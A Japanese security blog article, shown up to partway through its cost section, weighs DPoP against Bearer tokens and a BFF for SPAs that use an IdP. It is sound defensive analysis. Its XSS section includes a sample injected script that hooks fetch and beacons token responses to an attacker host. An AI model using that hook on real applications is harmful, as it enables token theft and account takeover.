---
title: "本当にあなたのアプリケーションに DPoP 認証方式は必要ですか？"
emoji: "🔑"
type: "tech"
topics: ["security", "oauth", "dpop", "spa", "bff"]
published: true
publication_name: "yumemi_inc"
---

# はじめに

DPoP（Demonstrating Proof of Possession，RFC 9449）は，OAuth 2.0 のトークンを「持っているだけでは使えない」ようにする拡張です。Auth0 などの IdP や認可サーバー製品にも，対応が広がってきました。

この記事では，**すでに IdP を使っている SPA で DPoP を有効にすると，何がどれだけ良くなるのか**を考えます。DPoP を入れると，クライアントには Proof を作る処理が，API には Proof を検証する処理が必要になり，nonce を使うならその追従も加わります。その手間に見合うかどうかは，DPoP が防ぐ攻撃と防がない攻撃を知らないと判断できません。

## この記事が扱う範囲

ブラウザで使う資格情報は，「JavaScript が送るトークンか，ブラウザが自動で送る Cookie か」と「Bearer か，鍵に紐付けるか」の 2 つの軸で，4 つに分けられます。

| | Bearer<br>（持っていれば使える） | 鍵に紐付ける<br>（持っているだけでは使えない） |
|:--|:--|:--|
| **トークン**<br>（JavaScript が `Authorization` ヘッダで送る） | 📍 **Bearer Token**<br>JavaScript から読める。盗まれればそのまま使える | 📍 **DPoP**<br>JavaScript が鍵で Proof に署名する。トークンだけ盗まれても使えない |
| **Cookie**<br>（ブラウザが自動で送る） | **Bearer Cookie**<br>HttpOnly なら JavaScript から読めない。盗まれればそのまま使える | **DBSC**<br>ブラウザが端末内で保護された鍵（TPM など）で短命な Cookie を更新する。Cookie だけ盗まれても，期限が切れれば使えなくなる |

この記事が扱うのは，📍 を付けた**上の行（Bearer Token と DPoP）** です。

下の行の Bearer Cookie は，この記事でも BFF とブラウザの間で使います。ただし，Cookie の作り方や DBSC との組み合わせ方は，別の記事にまとめました。

https://zenn.dev/yumemi_inc/articles/refresh-token-in-httponly-cookie

## この記事で比べる構成

この記事では，IdP を使う SPA の構成として以下の 3 つを比べます。

| 構成 | 概要 | ブラウザの JavaScript から見えるもの |
|:--|:--|:--|
| **A: Bearer** | SPA 向けの SDK の標準的な構成。トークンはブラウザに置き，リフレッシュトークンはローテーションで守る | アクセストークン，リフレッシュトークン |
| **B: DPoP** | A のトークンを DPoP の鍵に紐付ける | アクセストークン，リフレッシュトークン，鍵（読み出せないが使える） |
| **C: BFF** | トークンはサーバー側の BFF（Backend for Frontend）が持ち，ブラウザとはセッション Cookie でやりとりする | なし |

攻撃シナリオごとの差，設定や実装を誤ったときの影響，コストの順に比べて，どの構成を選ぶべきかを考えます。

A と C の中間には，リフレッシュトークンを Bearer Cookie に，アクセストークンを Bearer Token にする構成もあります。これは最後のコラムで触れます。

ブラウザで DPoP を検討することになるのは，BFF を置かずに SPA がトークンを持つ場合です。BFF を置けるなら，トークンはそもそもブラウザに来ません。BFF と API の間で DPoP を使うこともできますが，守れるのはトークンだけが漏れた場合に限られるので，FAPI 2.0 などの要件がない限り，多くの場合は過剰です。この記事の C は，ブラウザにトークンを置く A や B と比べるために載せています。

:::message
**IdP も OAuth も使っていない場合は，DPoP は検討の対象外です。**

DPoP は OAuth のトークンを守る仕組みなので，自分たちの SPA が自分たちの API を呼ぶだけなら，HttpOnly Cookie のセッション認証で足ります。JavaScript から見える資格情報がないので，この記事の C と同じく XSS に強い構成です。セッションを端末に紐付けたいなら，前述のとおり DBSC（Device Bound Session Credentials）を検討してください。
:::

**対象読者: IdP を使う SPA の認証構成を設計・レビューする立場の方々**

# DPoP とは？

## 仕組み: 鍵ペアと DPoP Proof JWT

DPoP では，クライアントが鍵ペアを生成し，**リクエストのたびに秘密鍵で署名した JWT（DPoP Proof）を `DPoP` ヘッダに付けて送ります。**

```http
GET /api/orders HTTP/1.1
Host: api.example.com
Authorization: DPoP eyJhbGciOiJFUzI1NiIs...
DPoP: eyJ0eXAiOiJkcG9wK2p3dCIsImFsZyI6IkVTMjU2IiwiandrIjp7...
```

DPoP Proof の中身は以下のようになっています。

```jsonc
// ヘッダ
{
    "typ": "dpop+jwt",
    "alg": "ES256",
    "jwk": { "kty": "EC", "crv": "P-256", "x": "...", "y": "..." }
}
// ペイロード
{
    "jti": "e1j3V_bKic8-LAEB",
    "htm": "GET",
    "htu": "https://api.example.com/api/orders",
    "iat": 1766188800,
    "ath": "fUHyO2r2Z3DZ53EsNrWBb0xWXoaNy59IiKCAqksmQEo"
}
```

| クレーム | 意味 |
|:--|:--|
| `jti` | Proof ごとに一意な ID。リプレイ検知に使う |
| `htm` / `htu` | この Proof が有効な HTTP メソッドと URL |
| `iat` | 作成時刻 |
| `ath` | 一緒に送るアクセストークンのハッシュ |

認可サーバーはアクセストークンを発行するとき，公開鍵の thumbprint（RFC 7638）を `cnf.jkt` クレームとしてトークンに埋め込みます。API は「Proof の署名が正しいか」「Proof の公開鍵がトークンの `cnf.jkt` と一致するか」「`htm` / `htu` / `ath` がこのリクエストと一致するか」を確かめます。

**アクセストークンだけを盗んでも，対応する秘密鍵がなければ Proof を作れないので使えません。**

## ブラウザでの鍵の保管

ブラウザでは，WebCrypto API で **`extractable: false`（取り出し不可）** な鍵を生成し，IndexedDB に保存するのが一般的です。

```typescript
const keyPair = await crypto.subtle.generateKey(
    { name: 'ECDSA', namedCurve: 'P-256' },
    false, // extractable: false
    ['sign', 'verify'],
);
// CryptoKey はそのまま IndexedDB に保存できる
await saveToIndexedDB('dpop-key', keyPair);
```

`extractable: false` な鍵は，JavaScript から秘密鍵のバイト列を読み出せません。XSS があっても，鍵そのものは外部に持ち出せません。

:::message alert
**読み出せないだけで，使うことはできます。** XSS で注入されたスクリプトは，同じページの中で `crypto.subtle.sign()` を呼び出して好きな Proof を作れます。
:::

## Server-Provided Nonce

サーバーは `DPoP-Nonce` ヘッダで nonce を払い出し，クライアントに次の Proof へ含めさせることができます。nonce を含まない Proof や期限切れの nonce の Proof は `use_dpop_nonce` エラーで拒否されるので，クライアントは新しい nonce を付けて再送します。サーバーは成功したレスポンスにも `DPoP-Nonce` ヘッダを付けて，先回りして nonce を更新できます。

nonce は，未来の時刻を入れた Proof を作り溜めて持ち出す攻撃への対策です。どう効くかは，XSS の節で扱います。

:::message
**nonce は DPoP の必須機能ではなく，サーバーが任意で要求できるオプションです。**

また，nonce は認可サーバーとリソースサーバーがそれぞれ別々に払い出します。API 呼び出しの Proof の作り溜めを防ぎたいなら，IdP だけでなく **自分たちの API でも nonce を要求する**必要があります。
:::

# 比較する 3 つの構成

## 構成 A: Bearer

IdP の SPA 向けの SDK を標準的に使う構成です。ログインは認可コードフロー（PKCE）で行い，SPA がトークンエンドポイントから直接トークンを受け取ります。

```mermaid
sequenceDiagram
    participant B as ブラウザ（SPA）
    participant I as IdP
    participant R as API

    Note over B: アクセストークン → メモリ<br>リフレッシュトークン → メモリ or localStorage

    B->>I: POST /token<br>ボディ: リフレッシュトークン
    I->>I: リフレッシュトークンを検証してローテーション<br>（使用済みならファミリーごと失効）
    I-->>B: 新しいアクセストークン<br>新しいリフレッシュトークン（JSON）
    B->>R: Authorization: Bearer アクセストークン
    R->>R: アクセストークンの署名を検証
    R-->>B: レスポンス
```

リフレッシュトークンを JavaScript から見える場所に置く以上，守る手段は**ローテーションと再利用検知**です。リフレッシュのたびに新しいリフレッシュトークンを発行して古いものを無効にし，無効にしたはずのトークンが再び使われたら，同じログインから派生したトークン（トークンファミリー）をまとめて失効させます。多くの IdP は，SPA に発行するリフレッシュトークンでこれを行います。

OAuth 2.0 のセキュリティベストプラクティスである RFC 9700 も，公開クライアントのリフレッシュトークンには「**送信者制約（DPoP など）をかける**」か「**ローテーションする**」のどちらかを求めています[^rfc9700]。A は後者にあたります。

一方で，RFC 9700 は**アクセストークン**には送信者制約の仕組みを使うべき（SHOULD）としています[^rfc9700-at]。A のアクセストークンは Bearer なので，この推奨には従っていません。

リフレッシュトークンの置き場所には，2 つの選択肢があります。

- **メモリ**: ページを読み込み直すと消えるので，そのたびに iframe での**サイレントな認可**（`prompt=none` などを付けた認可フローで，ユーザーの操作なしにトークンを取り直す）が要る。サードパーティ Cookie の制限で，ブラウザによっては動かない
- **`localStorage`**: 読み込み直しても残るが，XSS からまとめて読み出せる

どちらにしても，後で見るとおり，XSS があればリフレッシュトークンは読み出されます。

[^rfc9700]: [RFC 9700 Section 2.2.2](https://www.rfc-editor.org/rfc/rfc9700#section-2.2.2): "Refresh tokens for public clients MUST be sender-constrained or use refresh token rotation as described in Section 4.14."

[^rfc9700-at]: [RFC 9700 Section 2.2.1](https://www.rfc-editor.org/rfc/rfc9700#section-2.2.1): "Authorization and resource servers SHOULD use mechanisms for sender-constraining access tokens, such as mutual TLS ... or OAuth 2.0 Demonstrating Proof of Possession (DPoP)"

## 構成 B: DPoP

A のトークンを DPoP の鍵に紐付ける構成です。認可コードをトークンに交換するときに Proof を付けて，トークンを鍵に紐付けます。リフレッシュのときもトークンエンドポイントに Proof を付けて送ります。

```mermaid
sequenceDiagram
    participant B as ブラウザ（SPA）
    participant I as IdP
    participant R as API

    Note over B: 鍵 → IndexedDB（extractable: false）<br>アクセストークン → メモリ<br>リフレッシュトークン → メモリ or IndexedDB

    B->>I: POST /token<br>ボディ: リフレッシュトークン<br>DPoP: Proof（htu=/token）
    I->>I: Proof の署名を検証<br>Proof の鍵がリフレッシュトークンに紐付いた鍵と一致するか確認
    I-->>B: 新しいアクセストークン（cnf.jkt 入り）<br>新しいリフレッシュトークン（JSON）

    B->>R: Authorization: DPoP アクセストークン<br>DPoP: Proof（htm, htu, ath）
    opt API 側で nonce を要求し，nonce がないか期限切れの場合
        R-->>B: 401 use_dpop_nonce<br>DPoP-Nonce: 新しい nonce
        B->>R: nonce を入れた Proof で再送
    end
    R->>R: Proof の署名，htm / htu / iat / ath を検証<br>Proof の鍵が cnf.jkt と一致するか確認
    R-->>B: レスポンス
```

RFC 9449 は，公開クライアントに発行するリフレッシュトークンを Proof の公開鍵に紐付けることを MUST としています[^rfc9449-rt]。IdP はリフレッシュのたびに，Proof の鍵が紐付けた鍵と一致するかを確かめます。

IdP 側の対応は，多くの場合，設定で DPoP を有効にするだけです。一方で，**自分たちの API が Proof を検証する部分**は，自分たちで入れる必要があります。これを忘れると，DPoP のトークンも Bearer と同じように通ってしまいます（後述）。

B では，**API 側で nonce を要求するかどうか**で，XSS に対する効果が変わります。以降は「B」と「B + nonce」を書き分けます。

[^rfc9449-rt]: [RFC 9449 Section 5](https://www.rfc-editor.org/rfc/rfc9449#section-5): "When an authorization server supporting DPoP issues a refresh token to a public client that presents a valid DPoP proof at the token endpoint, the refresh token MUST be bound to the respective public key."

## 構成 C: BFF

トークンをブラウザに置かない構成です。BFF は IdP に対して Confidential Client（クライアントシークレットなどで自分を認証できるクライアント）として振る舞い，トークンをサーバー側で保持します。ブラウザと BFF の間は，HttpOnly のセッション Cookie でやりとりします。

```mermaid
sequenceDiagram
    participant B as ブラウザ（SPA）
    participant F as BFF
    participant I as IdP
    participant R as API

    Note over B: セッション ID → HttpOnly Cookie<br>JavaScript から見えるトークンはない
    Note over F: アクセストークン，リフレッシュトークン → サーバー側

    B->>F: GET /api/orders<br>Cookie: セッション ID（ブラウザが自動で付ける）
    opt アクセストークンの期限が切れている場合
        F->>I: POST /token<br>リフレッシュトークン + クライアント認証
        I-->>F: 新しいアクセストークン
    end
    F->>R: Authorization: Bearer アクセストークン
    R-->>F: レスポンス
    F-->>B: レスポンス
```

セッション Cookie には，`__Host-` プレフィックス，`HttpOnly`，`Secure`，`SameSite=Lax` または `Strict` を付けます。Cookie で認証するので，BFF は SPA と同じ site に置く必要があり，BFF のすべての状態変更系のエンドポイントで CSRF を防ぐ必要があります（GET に副作用を持たせず，`Origin` ヘッダを確かめる）。

RFC 10017（OAuth 2.0 for Browser-Based Applications）は，業務アプリケーション，機密性の高いアプリケーション，個人データを扱うアプリケーションには BFF を強く推奨しています。

# 攻撃シナリオ別に比べる

攻撃シナリオごとに，A・B・C の違いを見ていきます。図では，赤は攻撃が通る流れ，緑は守りが効く流れを表します。

## XSS

XSS の被害は，**XSS が動いている間**と **XSS が止まった後**に分けて考えます。XSS が止まるのは，被害者がタブを閉じたときや，脆弱性が修正されたときです。

### 実行中のなりすまし操作 → どれも防げない

XSS が動いている間，攻撃者はトークンを持ち出さなくても，**被害者のブラウザの中から，被害者として API を呼べます。** メールアドレスやパスワードの変更，認証手段の追加なども，この間にできてしまいます。

A ではトークンをそのまま使えます。B でも，`extractable: false` な鍵はその場で使えるので，好きな URL への Proof を作れます。C でも，ブラウザは BFF への `fetch` にセッション Cookie を自動で付けるので，被害者として BFF を呼べます。どの構成でも防げません。

RFC 9449 も，XSS がブラウザの中で鍵を使うことは DPoP の対象外だと明記しています[^rfc9449-xss]。以降の節で比べるのは，**XSS が止まった後に何が残るか**です。

[^rfc9449-xss]: [RFC 9449 Section 2](https://www.rfc-editor.org/rfc/rfc9449#section-2) では，XSS には XSS そのものを防ぐこと以外に現実的な防御がおそらくないとして，DPoP の対象外（out of scope）としています。

### リフレッシュトークンの窃取 → DPoP が最も効く場面

| | A: Bearer | B: DPoP | C: BFF |
|:--|:--|:--|:--|
| XSS がリフレッシュトークンを読めるか | 読める | 読める | ブラウザにない |
| 持ち出したリフレッシュトークンを攻撃者の手元で使えるか | ❌ 使える | ✅ 使えない | ✅ 持ち出せない |

A では，リフレッシュトークンは JavaScript から見える場所にあります。`localStorage` なら直接読めますし，メモリに置いていても，注入されたスクリプトは `fetch` を差し替えてトークンエンドポイントとのやりとりを横取りできます。

```typescript
// 注入されたスクリプト
const originalFetch = window.fetch;
window.fetch = async (input, init) => {
    const res = await originalFetch(input, init);
    if (String(input).endsWith('/token')) {
        // レスポンスを複製して，トークンを攻撃者のサーバーに送る
        navigator.sendBeacon('https://attacker.example/collect', await res.clone().text());
    }
    return res;
};
```

持ち出したリフレッシュトークンは Bearer なので，攻撃者は自分のマシンからリフレッシュを続けられます。ローテーションの再利用検知が働くのは，**攻撃者と正規ユーザーの両方が同じトークンを使った後**です。

- 正規ユーザーがまだ使っているなら，次に正規ユーザーがリフレッシュした時点で再利用として検知され，ファミリーごと失効する
- 被害者がタブを閉じて戻ってこなければ，検知されない
- リフレッシュトークンをメモリに置いている場合は，被害者が戻ってきても検知されない。正規側のトークンはタブを閉じた時点で消えていて，戻ってきた被害者は新しいトークンファミリーを取り直すから

```mermaid
sequenceDiagram
    participant U as 正規ユーザー
    participant X as 攻撃者
    participant I as IdP

    Note over U,X: XSS で RT1 を持ち出される
    X->>I: RT1 でリフレッシュ
    I-->>X: RT2（RT1 は使用済みになる）
    X->>I: RT2 でリフレッシュ
    I-->>X: RT3
    alt 正規ユーザーが戻ってくる
        rect rgb(220, 245, 220)
            U->>I: RT1 でリフレッシュ
            I->>I: 使用済みの RT1 → 再利用を検知
            I-->>U: ファミリーごと失効<br>（攻撃者の RT3 も使えなくなる）
        end
    else 正規ユーザーが戻ってこない（またはメモリ保管で RT1 が消えている）
        rect rgb(255, 228, 228)
            X->>I: RT3，RT4，… とリフレッシュを続ける
            Note over X,I: 絶対的な有効期限まで止まらない
        end
    end
```

検知されなければ，攻撃者がリフレッシュを続ける限りアイドルタイムアウトも効かないので，攻撃者は**トークンファミリーの絶対的な有効期限まで**リフレッシュを続けられます。IdP によっては絶対的な有効期限を設けない設定もできるので，ローテーションしても延びない上限があるかを確かめておいてください。

B では，リフレッシュトークンを読めても，リフレッシュには鍵で署名した Proof が要ります。攻撃者はトークンエンドポイント宛ての Proof を作り溜めて持ち出すこともできますが，そうして手元で取得したアクセストークンは使えません。API 宛ての Proof には `ath`（アクセストークンのハッシュ）が要るので，**まだ存在しないアクセストークンのための Proof は事前に作れない**からです[^rfc9449-ath]。

**XSS に対して DPoP が最も役に立つのは，この場面です。** 持ち出されたリフレッシュトークンは，A では有効期限まで使われ続けますが，B では攻撃者の手元で使えません。

[^rfc9449-ath]: [RFC 9449 Section 2](https://www.rfc-editor.org/rfc/rfc9449#section-2): "access tokens obtained with an exfiltrated refresh token and pre-computed proofs will be unusable"

### アクセストークンの窃取 → DPoP でも残り，nonce で縮められる

| | A: Bearer | B: DPoP | B: DPoP + nonce | C: BFF |
|:--|:--|:--|:--|:--|
| XSS が止まった後 | ⚠️ 持ち出したアクセストークンを，有効期限が切れるまで使える | ⚠️ 作り溜めた Proof の分だけ，有効期限が切れるまで使える | ⚠️ nonce の有効期間内だけ使われる | ✅ 持ち出せるものがない |

A では，持ち出したアクセストークンは Bearer なので，攻撃者は自分のマシンから自由に API を呼べます。被害者がタブを閉じても，有効期限が切れるまでは止められません。被害の期間はリフレッシュトークンの窃取より短いものの，蓄積型 XSS で多数の被害者のトークンを集めれば，それらをまとめて使うこともできます。

B では，API を呼ぶには被害者のブラウザにある鍵で署名した Proof が必要です。ただし，XSS は動いている間に，**未来の `iat` を入れた Proof を作り溜めて**，アクセストークンと一緒に持ち出せます。いま手元にあるアクセストークンなら `ath` も計算できるので，作り溜めた Proof はそのアクセストークンが切れるまで使えます。

```mermaid
sequenceDiagram
    participant X as XSS（被害者のブラウザ）
    participant A as 攻撃者
    participant R as API

    Note over X: いまのアクセストークン AT1 なら<br>ath を計算できる
    rect rgb(255, 228, 228)
        X->>X: 鍵で Proof を作り溜める<br>GET /api/orders を 10:05 用，10:10 用，…
        X->>A: AT1 と Proof の束を送る
        Note over X: 被害者がタブを閉じる（XSS が止まる）
        A->>R: AT1 + 10:05 用の Proof
        R-->>A: 200（作り溜めた分は通る）
    end
    rect rgb(220, 245, 220)
        Note over A: 作っていないメソッドや URL は呼べない<br>AT1 が切れた後のトークン用の Proof も作れない
        Note over A,R: API が nonce を要求していれば，<br>その nonce の有効期間を過ぎた時点で止まる
    end
```

ただし，攻撃者は呼びたいメソッドと URL，時刻の組み合わせを先に決めて Proof を作っておく必要があります。`/api/orders/123` のように ID がパスに入る URL は，後から分かった ID では呼べません。API が `jti` を記録していれば，1 つの Proof は 1 回しか使えません。

一方で，URL を予測できる API は呼べます。`htu` にクエリは含まれないので，`/api/orders?page=2` のようにクエリだけが違う呼び出しなら，URL を個別に予測する必要もありません。**nonce なしの DPoP では，アクセストークンの悪用を防ぎきれません。**

API が nonce を要求していれば，作り溜めた Proof が使えるのはその nonce が有効な間だけです。XSS はいまの nonce を読めるので完全には防げませんが，nonce の有効期間を短くするほど，この時間は縮みます。

C では，ブラウザにトークンがないので，XSS が止まった後に攻撃者に残るものはありません。

### 攻撃者の鍵でログインし直される → DPoP でも防げない

ここまでは，攻撃者が被害者のトークンを盗む場合の話でした。XSS は，**正規の手順どおりにログインし直して，自分用のトークンを手に入れる**こともできます。

:::message
**IdP は，SPA に渡すトークンとは別に，IdP 自身のドメインの Cookie でログインセッションを管理しています。**

一度ログインすれば，次の認可リクエストではパスワードを聞かずに認可コードを返します。シングルサインオンや SDK のサイレントな認可は，この仕組みで動いています。
:::

XSS は，**被害者が開いている SPA のページの中に**見えない iframe を作り，IdP の認可エンドポイントを開いてサイレントな認可を走らせます。IdP はパスワードの入力や同意の画面なしに，SPA が登録したリダイレクト URI に認可コードを返します。リダイレクト URI は SPA と同じオリジンなので，XSS はそのコードを読めます。SDK がページを読み込み直すたびにトークンを取り直すのと同じ手順です。

攻撃者が自分のサイトで同じ iframe を開いても，認可コードは SPA のリダイレクト URI に返るので読めません。SPA のオリジンでスクリプトが動いていること，つまり XSS が前提です。

こうして得たコードをトークンに交換すれば，**被害者とは別の，新しいトークンファミリー**が手に入ります。

- A では，そのまま Bearer のリフレッシュトークンが手に入る
- B では，**自分で生成した `extractable: true` な鍵**の Proof を付けて交換すれば，攻撃者の鍵に紐付いたトークンが手に入る。トークンは最初から攻撃者の鍵に紐付けて発行されているので，DPoP の検証は正しく通ってしまう。`extractable: false` で守れるのは正規の SPA が作った鍵だけ。nonce があっても防げない

```mermaid
sequenceDiagram
    participant X as XSS（被害者のブラウザ）
    participant I as IdP
    participant A as 攻撃者

    Note over I: IdP のドメインの Cookie に<br>被害者のログインセッションが残っている
    rect rgb(255, 228, 228)
        X->>I: SPA のページの中の見えない iframe から<br>認可リクエスト（prompt=none）
        I-->>X: SPA のリダイレクト URI に認可コード<br>（パスワードの入力も同意の画面もない）
        X->>I: 認可コード + 攻撃者の鍵の Proof でトークンに交換
        I-->>X: 攻撃者の鍵に紐付いたトークン<br>（被害者とは別のファミリー）
        X->>A: トークンと鍵を送る
        Note over A: XSS が止まった後も，<br>リフレッシュトークンの有効期限いっぱい使える
    end
```

どちらも，XSS が止まった後も**リフレッシュトークンの有効期限いっぱい**，攻撃者の手元で使い続けられます。被害者のトークンとは別のファミリーなので，ローテーションの再利用検知も働きません。RFC 10017 も，この攻撃にはアクセストークンの短い有効期限もローテーションも DPoP も効かないとしています[^rfc10017-new]。

C では，BFF が Confidential Client なので，XSS が認可コードを横取りしても，クライアント認証なしではトークンに交換できません。BFF のログインフローを通しても，結果はセッション Cookie としてブラウザに入るだけで，攻撃者の手元には何も残りません。

この攻撃が成り立つのは，IdP にログインセッションが残っていて，**ユーザーの操作なしに認可が通る**場合です。IdP が SPA と別の site にあると，サードパーティ Cookie を遮断したり分離したりするブラウザ（Safari や Firefox）では，iframe の中に IdP の Cookie が送られないので，iframe の手口は失敗します。ただし，IdP を SPA と同じ site のカスタムドメイン（例: `login.example.com`）に置いていれば，この制限を受けずに通ります。IdP で iframe からの認可を拒否すれば見えない iframe の手口は止まりますが，ポップアップや，背後に開くウィンドウ（pop-under）でも同じことができます。毎回ユーザーの操作を求めれば防げますが，シングルサインオンが成り立たなくなるので，RFC 10017 も推奨していません。

:::message alert
**この穴は，ブラウザにトークンを置く構成では塞ぎきれません。**

IdP のログインセッションを短くすれば機会は減らせますが，根本的な対策は C のようにトークンをブラウザに置かないことです。
:::

[^rfc10017-new]: [RFC 10017 Section 5.1.3](https://www.rfc-editor.org/rfc/rfc10017#section-5.1.3): "Short access token lifetimes and refresh token rotation are ineffective, since the attacker has a fresh, independent set of tokens." 同じ節は，攻撃者が自分の鍵ペアで DPoP を使えるので DPoP も効かないとし，この攻撃に対してフロントエンドだけで取れる現実的な対策はないとしています。

## CSRF

A と B は Cookie を使わないので，**トークンや API 呼び出しに対する CSRF は起こりません。** ブラウザが自動で付けて送る認証情報がないためです。ログインのリダイレクトに対する CSRF は，`state` や PKCE で防ぎます。

C は Cookie で認証するので，BFF のすべての状態変更系のエンドポイントで CSRF を防ぐ必要があります。`SameSite` は同じ site のサブドメインからのリクエストを止められないので，`Origin` の確認と，サブドメインからの Cookie の注入（Cookie Tossing）を防ぐ `__Host-` プレフィックスも要ります。多くのフレームワークに標準の対策がありますが，適用が漏れたエンドポイントは攻撃を受けます。

## ログなどからのトークン漏洩

TLS があるので，通信経路の盗聴は考えません。ここで想定するのは，**リバースプロキシ，API ゲートウェイ，APM，アクセスログなどにトークンが記録される**経路です。XSS と違って，攻撃者はトークンだけを手に入れ，クライアントの中でコードを動かすことはできません。

| 漏れるもの | A: Bearer | B: DPoP | C: BFF |
|:--|:--|:--|:--|
| アクセストークン（`Authorization` ヘッダ） | ⚠️ 有効期限内は使われる | ⚠️ 鍵がないので新しい Proof は作れない<br>（`jti` を記録しなければ，同じリクエストの再送は残る） | ⚠️ 有効期限内は使われる<br>（BFF と API の間） |
| リフレッシュトークン | ❌ 使われる<br>（POST のボディなので，記録される機会は少ない） | ✅ 鍵がないので使えない | ✅ クライアント認証がないので使えない |
| セッション Cookie（`Cookie` ヘッダ） | ― | ― | ❌ 使われる<br>（サーバー側でセッションを消すまで） |

B では，攻撃者は鍵を持たないので新しい Proof を作れません。ログに Proof も一緒に残っていたとしても，その Proof は `htm` と `htu` で特定のリクエストに，`iat` で短い時間に限られます。API が受け取った `jti` を記録していれば，同じ Proof は 2 度使えません。`jti` の記録は RFC 9449 では任意なので，記録していなければ，許容幅の間に同じリクエストを再送される余地は残ります。

C では，ブラウザと BFF の間のセッション Cookie も Bearer です。ログに残れば，そのままセッションを乗っ取られます。また，BFF と API の間のアクセストークンも Bearer です。こちらは DPoP を使えば，B と同じく守れます。

ログからの漏洩には，nonce なしの DPoP でも有効です。ただし，**ログに認証情報を残さない**対策は，DPoP を使うかどうかにかかわらず必要です。

## 端末のマルウェアとブラウザ拡張

端末のマルウェア，特に情報を盗み出す infostealer は，ブラウザのプロファイルにある Cookie やストレージを持ち出します。

- A の `localStorage` のリフレッシュトークンも，C のセッション Cookie も，Bearer なので持ち出されれば使われる
- B では鍵も必要になるので，攻撃の手間は増える。しかし，WebCrypto の `extractable: false` な鍵はハードウェアではなくブラウザのプロファイルの中に保存されるのが一般的なので，プロファイルごと持ち出されれば守れない可能性が高い
- 権限の強いブラウザ拡張は，ページの中で鍵もトークンも使える

**どの構成でも，防げるとは言えません。** C のセッション Cookie なら，対応するブラウザでは DBSC で端末に紐付けて，持ち出された Cookie が使える時間を縮められます。ただし，端末にマルウェアがいる間の操作までは防げません。

## 比較表で整理

✅ は防げる，⚠️ は被害がアクセストークンの有効期限 1 回分以内に限られるか条件付きで防げる，❌ は防げないか被害がリフレッシュトークンの有効期限に及ぶ，を表します。どれも，**すべてを正しく設定・実装できた場合**の比較です。

| 攻撃シナリオ | A: Bearer | B: DPoP | B: DPoP + nonce | C: BFF |
|:--|:--|:--|:--|:--|
| XSS: 実行中のなりすまし操作 | ❌ 防げない | ❌ 防げない | ❌ 防げない | ❌ 防げない |
| XSS: 窃取したリフレッシュトークンを<br>攻撃者の手元で使う | ❌ 攻撃者の手元で<br>リフレッシュを続けられる | ✅ 読めるが<br>攻撃者の手元では使えない | ✅ 読めるが<br>攻撃者の手元では使えない | ✅ ブラウザにない |
| XSS: 窃取したアクセストークンを<br>攻撃者の手元で使う | ⚠️ 有効期限内は使われる | ⚠️ 作り溜めた Proof の分は使われる | ⚠️ nonce の有効期間内だけ | ✅ ブラウザにない |
| **XSS: 攻撃者の鍵でログインし直される**<br>（ユーザーの操作なしに認可が通る場合） | ❌ リフレッシュトークンの有効期限いっぱい | ❌ リフレッシュトークンの有効期限いっぱい | ❌ リフレッシュトークンの有効期限いっぱい | ✅ 得られるものがない |
| CSRF | ✅ 起こらない | ✅ 起こらない | ✅ 起こらない | ⚠️ `__Host-` プレフィックス，`SameSite` 属性，`Origin` ヘッダの検証で防げる<br>（すべての状態変更系のエンドポイントで必要） |
| ログから漏洩したアクセストークンの使用 | ⚠️ 有効期限内は使われる | ⚠️ `jti` を記録すれば防げる<br>（記録しなければ，同じリクエストの再送は残る） | ⚠️ `jti` を記録すれば防げる<br>（記録しなければ，同じリクエストの再送は残る） | ⚠️ 有効期限内は使われる<br>（BFF と API の間で DPoP を使えば防げる） |
| ログから漏洩したリフレッシュトークンの使用 | ❌ 使われる | ✅ 防げる | ✅ 防げる | ✅ 防げる |
| ログから漏洩したセッション Cookie の使用 | ― | ― | ― | ❌ 使われる |
| 侵害された API が，受け取ったアクセストークンを<br>他の API で使う | ⚠️ `aud`（宛先）を API ごとに絞れば防げる | ✅ `htu` が違うので使えない | ✅ `htu` が違うので使えない | ⚠️ `aud`（宛先）を API ごとに絞れば防げる |
| 端末のマルウェア（infostealer） | ❌ 防げない | ❌ 手間は増えるが<br>防げるとは言えない | ❌ 手間は増えるが<br>防げるとは言えない | ❌ 防げない<br>（対応ブラウザでは DBSC で軽減できる） |

# 設定や実装を誤るとどうなるか

前の章の比較は，すべてを正しく設定・実装できた場合のものです。ここでは，B と C について，誤りがあった場合を見ていきます。

## B: 実装を誤ると A に退行してしまう

B の守りが成り立つのは，以下が**すべて**満たされている場合だけです。

- 鍵が `extractable: false` で生成されている（`generateKey` の引数 1 つ）
- IdP が，リフレッシュのたびに鍵の紐付けを確かめている
- **自分たちの API が，Proof を正しく検証している。** `cnf.jkt` を持つトークンが `Authorization: Bearer` で届いたら拒否している，`cnf.jkt` と Proof の鍵の一致を確かめている，`htm` / `htu` / `ath` / `iat` を確かめている

IdP の側は，実績のある製品なら正しく実装されていることが期待できます。注意が要るのは，**自分たちの API の検証**です。API が Proof を確かめずにトークンの署名だけを検証していれば，持ち出されたアクセストークンは Bearer と同じように使えます。

どれかが欠けても，B は A より悪くなるわけではなく，**A に退行するだけ**です。ただし，**誤っていることに気づきにくいのが問題です。**

鍵が `extractable: true` でも，API が Proof を検証していなくても，正規のユーザーのリクエストは通るので，正常系のテストでは見つかりません。DPoP で守られていると思い込んで，アクセストークンの有効期限を延ばしたり，ログのマスクを怠ったりするおそれもあります。

B を選ぶなら，以下を必ず行ってください。

- **失敗側のテストを書く。** 「Proof なしで API を呼ぶと拒否される」「DPoP のアクセストークンを `Authorization: Bearer` で送ると拒否される」「別の鍵の Proof で API を呼ぶと拒否される」「別の鍵の Proof でリフレッシュすると拒否される」ことを確かめる
- **ローテーションと再利用検知は外さない。** RFC 9700 はどちらか一方でよいとしているが，鍵の紐付けが壊れていたときの 2 段目の守りになる

## C: 実装を誤ると A にはなかった脆弱性が生まれる

C ではブラウザにトークンがなく，セッション Cookie も `HttpOnly` なので JavaScript から読めません。クライアント側の JavaScript にバグがあっても，これは変わりません。

一方で，BFF の Cookie まわりと中継の実装を誤ると，以下のような脆弱性が生まれます。

- CSRF 対策の漏れたエンドポイントができる
- ログイン時にセッション ID を作り直し忘れて，セッション固定攻撃を受ける
- BFF のプロキシが任意の URL に中継してしまい，攻撃者の指定した宛先にアクセストークンを送る

どれも A では起こらない問題で，B と同じく正常系のテストでは見つかりません。

ただ，これらの不備はどれもセッション認証で長く使われてきた，フレームワークの助けを得やすい部分です。

# 構成ごとのコスト

## B のコスト

### 実装の複雑さ

- **API での Proof の検証**: 署名，`cnf.jkt`，`htm` / `htu` / `ath` / `iat` を確かめる。前述のとおり，ここを誤ると DPoP の意味がなくなる
